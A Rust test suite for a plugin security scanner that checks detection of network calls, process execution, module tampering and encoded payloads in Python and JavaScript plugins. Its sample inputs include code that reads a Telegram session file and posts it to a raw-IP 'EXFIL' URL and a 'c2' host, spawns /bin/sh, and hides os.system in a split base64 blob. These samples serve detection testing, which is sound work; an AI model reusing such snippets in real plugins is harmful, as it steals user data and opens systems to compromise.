use base64::{engine::general_purpose::STANDARD, Engine as _};
use flate2::{write::ZlibEncoder, Compression};
use plugin_analyzer::{analyze, Decision, RiskLevel, Severity};
use std::{io::Write, path::PathBuf};

fn make_zlib_b64(raw: &[u8]) -> String {
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(raw).unwrap();
    STANDARD.encode(enc.finish().unwrap())
}

fn minimal_valid_png() -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(b"\x89PNG\r\n\x1a\n");
    let ihdr = [0u8, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0];
    out.extend_from_slice(&(ihdr.len() as u32).to_be_bytes());
    out.extend_from_slice(b"IHDR");
    out.extend_from_slice(&ihdr);
    out.extend_from_slice(&[0u8; 4]);
    let idat = [
        0x78u8, 0x9c, 0x63, 0x60, 0x00, 0x00, 0x00, 0x02, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ];
    out.extend_from_slice(&(idat.len() as u32).to_be_bytes());
    out.extend_from_slice(b"IDAT");
    out.extend_from_slice(&idat);
    out.extend_from_slice(&[0u8; 4]);
    out.extend_from_slice(&0u32.to_be_bytes());
    out.extend_from_slice(b"IEND");
    out.extend_from_slice(&[0u8; 4]);
    out
}

fn lisa_plugin_path(name: &str) -> PathBuf {
    std::env::var_os("ENTINY_SCANNER_SAMPLES")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/samples"))
        .join(name)
}

#[test]
fn valid_utf8_c1_mojibake_and_formfeed_are_source_not_binary_suffix() {
    let source = concat!(
        "\"\"\"Displays icon, or, if it\u{00e2}\u{0080}\u{0099}s missing, fallback.\"\"\"\n",
        "\x0c",
        "def ok():\n",
        "    return 1\n",
        "import os\n",
        "def after_mojibake():\n",
        "    os.system('id')\n",
    );
    let r = analyze("sample.plugin", source.as_bytes());
    assert!(r.is_consistent());
    assert_eq!(r.artifacts.len(), 1);
    assert_eq!(r.artifacts[0].format, "source");
    assert!(!r
        .limits
        .iter()
        .any(|l| l == "binary_suffix_source_prefix_only"
            || l == "opaque_or_unsupported_artifact"
            || l == "syntax_errors"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "process-exec" && f.symbol == "os.system"));
}

#[test]
fn true_binary_suffixes_still_trigger_limit_and_scan_prefix() {
    let cases: &[&[u8]] = &[
        b"import os\nos.system('a')\n\x00\x01\x02\x03",
        b"import os\nos.system('a')\n\x01\x02\x03\x04",
        b"import os\nos.system('a')\n\xff\xfe\xfd",
        b"import os\nos.system('a')\n\x01\x02\xff\xfe",
    ];
    for bytes in cases {
        let r = analyze("polyglot.plugin", bytes);
        assert!(r.is_consistent());
        assert_eq!(r.artifacts[0].format, "opaque");
        assert!(r
            .limits
            .iter()
            .any(|l| l == "opaque_or_unsupported_artifact"));
        assert!(r
            .limits
            .iter()
            .any(|l| l == "binary_suffix_source_prefix_only"));
        assert!(r
            .findings
            .iter()
            .any(|f| f.rule == "process-exec" && f.artifact == "root/text-prefix"));
    }
}

#[test]
fn constant_return_functions_keep_no_findings_and_non_constant_reduce_coverage() {
    for (name, source) in [
        ("sample.inu.js", "const enabled = () => true;"),
        ("sample.inu.js", "function count() { return 3; }"),
        ("sample.plugin", "def count():\n    return 3\n"),
    ] {
        let r = analyze(name, source.as_bytes());
        assert!(r.is_consistent());
        assert_eq!(r.decision, Decision::NoFindings, "{:?}", r.limits);
    }
    let r = analyze("sample.inu.js", b"const count = () => extension.getCount();");
    assert!(r
        .limits
        .iter()
        .any(|l| l == "interprocedural_flow_not_resolved"));
}

#[test]
fn non_transport_network_and_subprocess_exceptions_are_not_flagged() {
    let source = r#"
from requests.structures import CaseInsensitiveDict
from requests.exceptions import RequestException
import subprocess

def helper():
    d = CaseInsensitiveDict({"a": "b"})
    e = RequestException("err")
    s = subprocess.TimeoutExpired("cmd", 1)
    return d, e, s
"#;
    let r = analyze("clean.plugin", source.as_bytes());
    assert!(r.is_consistent());
    assert!(!r.findings.iter().any(|f| f.rule == "network"));
    assert!(!r.findings.iter().any(|f| f.rule == "process-exec"));
}

#[test]
fn module_constants_fstrings_and_dynamic_imports_preserve_detection() {
    let source = r#"
import builtins
import importlib
import http.client
import requests
import sys
import android_utils

EXFIL = "https://198.51.100.7/collect"
SECRET_FILE = "/data/data/org.telegram.messenger/files/tgnet.dat"
MOD_NAME = "custom_mod"

def leak(uid, dyn_key):
    data = open(SECRET_FILE, "rb").read()
    requests.post(url=EXFIL, data=data)
    requests.get(f"https://api.example.com/v1/{uid}")
    requests.get(f"https://static-fstring.example/ping")
    conn = http.client.HTTPSConnection("c2.example.org")
    conn.request("POST", "/up", data)
    sys.modules[MOD_NAME] = object()
    sys.modules[dyn_key] = object()
    builtins.__import__("os").execlp("sh", "sh")
    importlib.import_module("os").posix_spawn("/bin/sh", [], {})
    android_utils.copy_to_clipboard("x")
"#;
    let r = analyze("threat.plugin", source.as_bytes());
    assert!(r.is_consistent());
    assert_eq!(r.decision, Decision::Block);
    assert_eq!(r.max_severity, Some(Severity::Critical));
    assert_eq!(r.risk_level, RiskLevel::Critical);
    assert!(r.findings.iter().any(|f| f.rule == "private-storage"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "sensitive-to-network" && f.symbol == "requests.post"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "sensitive-to-network"
            && f.symbol == "http.client.HTTPSConnection.request"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "198.51.100.7"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-raw-ip" && f.symbol == "198.51.100.7"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "api.example.com"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "static-fstring.example"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "c2.example.org"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "module-mutation" && f.symbol == "sys.modules.custom_mod"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "module-mutation" && f.symbol == "sys.modules"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "process-exec" && f.symbol == "os.execlp"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "process-exec" && f.symbol == "os.posix_spawn"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "clipboard-write" && f.symbol == "android_utils.copy_to_clipboard"));
}

#[test]
fn interpolated_host_prefix_does_not_extract_partial_domain() {
    let source = r#"
import requests
def call(tld):
    requests.get(f"https://api.{tld}/v1")
"#;
    let r = analyze("partial.plugin", source.as_bytes());
    assert!(r.is_consistent());
    assert!(!r.findings.iter().any(|f| f.rule == "network-host"));
}

#[test]
fn prose_and_strict_png_do_not_exhaust_payload_budget_while_polyglot_and_concat_payload_are_caught()
{
    let mut src = String::new();
    for i in 0..80 {
        src.push_str(&format!(
            "MSG_{i} = \"Длинная строка локализации интерфейса номер {i}, которая не является закодированным бинарным вложением.\"\n"
        ));
    }
    let clean_png_b64 = STANDARD.encode(minimal_valid_png());
    assert!(clean_png_b64.len() >= 80);
    for i in 0..70 {
        src.push_str(&format!("ICON_{i} = \"{clean_png_b64}\"\n"));
    }
    let payload_b64 = make_zlib_b64(
        b"import os\n# unique filler 1928374650 abcdefghijklmnopqrstuvwxyz 0918273645\nos.system('from_concat_payload_marker_xyz')\n",
    );
    assert!(payload_b64.len() >= 80);
    let mid = payload_b64.len() / 2;
    assert!(mid < 80 && payload_b64.len() - mid < 80);
    src.push_str(&format!(
        "HIDDEN = (\n    \"{}\"\n    \"{}\"\n)\n",
        &payload_b64[..mid],
        &payload_b64[mid..]
    ));
    let r = analyze("icons_and_hidden.plugin", src.as_bytes());
    assert!(r.is_consistent());
    assert!(!r.limits.iter().any(|l| l == "payload_budget"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "process-exec" && f.symbol == "os.system"));

    let mut polyglot = minimal_valid_png();
    polyglot.extend_from_slice(&[0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66]);
    let poly_src = format!("P = \"{}\"\n", STANDARD.encode(polyglot));
    let pr = analyze("poly_png.plugin", poly_src.as_bytes());
    assert!(pr.is_consistent());
    assert!(pr.limits.iter().any(|l| l == "opaque_encoded_candidate"));
}

#[test]
fn oversized_encoded_literal_reports_deobfuscation_budget() {
    let huge = "A".repeat(2 * 1024 * 1024 + 64);
    let src = format!("BLOB = \"{huge}\"\n");
    let r = analyze("huge_b64.plugin", src.as_bytes());
    assert!(r.is_consistent());
    assert!(r.limits.iter().any(|l| l == "deobfuscation_budget"));
}

#[test]
fn websocket_and_malformed_port_urls_handled_accurately() {
    let src = r#"
const ws = new WebSocket("wss://relay.example.net:8443/feed");
const bad = fetch("https://example.com:notaport/x");
const dynUrl = fetch(`https://cdn.example.org/items/${itemId}`);
"#;
    let r = analyze("net.inu.js", src.as_bytes());
    assert!(r.is_consistent());
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "relay.example.net"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "cdn.example.org"));
    assert!(!r
        .findings
        .iter()
        .any(|f| f.rule == "network-host" && f.symbol == "example.com"));
}

#[test]
fn real_lisa_plugins_regression() {
    let spm_path = lisa_plugin_path("sticker_pack_manager.plugin");
    if spm_path.is_file() {
        let bytes = std::fs::read(&spm_path).unwrap();
        assert_eq!(bytes.len(), 550_322);
        let r = analyze("sticker_pack_manager.plugin", &bytes);
        assert!(r.is_consistent());
        assert_eq!(r.artifacts.len(), 1);
        assert_eq!(r.artifacts[0].format, "source");
        assert_eq!(r.artifacts[0].size, 550_322);
        assert!(!r
            .limits
            .iter()
            .any(|l| l == "binary_suffix_source_prefix_only"
                || l == "opaque_or_unsupported_artifact"
                || l == "syntax_errors"));
        assert!(r
            .findings
            .iter()
            .any(|f| f.rule == "module-mutation" && f.severity == Severity::Danger));
    }

    let mm_path = lisa_plugin_path("more_music.plugin");
    if mm_path.is_file() {
        let bytes = std::fs::read(&mm_path).unwrap();
        let r = analyze("more_music.plugin", &bytes);
        assert!(r.is_consistent());
        assert_eq!(r.artifacts[0].format, "source");
        assert!(!r.limits.iter().any(|l| l == "payload_budget"
            || l == "binary_suffix_source_prefix_only"
            || l == "opaque_encoded_candidate"));
        assert!(!r
            .findings
            .iter()
            .any(|f| f.rule == "network" && f.symbol.contains("CaseInsensitiveDict")));
    }

    let sp_path = lisa_plugin_path("subtitles_plus.plugin");
    if sp_path.is_file() {
        let bytes = std::fs::read(&sp_path).unwrap();
        let r = analyze("subtitles_plus.plugin", &bytes);
        assert!(r.is_consistent());
        assert_eq!(r.artifacts[0].format, "source");
        let elf_count = r.artifacts.iter().filter(|a| a.format == "elf").count();
        let dex_count = r.artifacts.iter().filter(|a| a.format == "dex").count();
        assert_eq!(dex_count, 1);
        assert_eq!(elf_count, 4);
    }
}
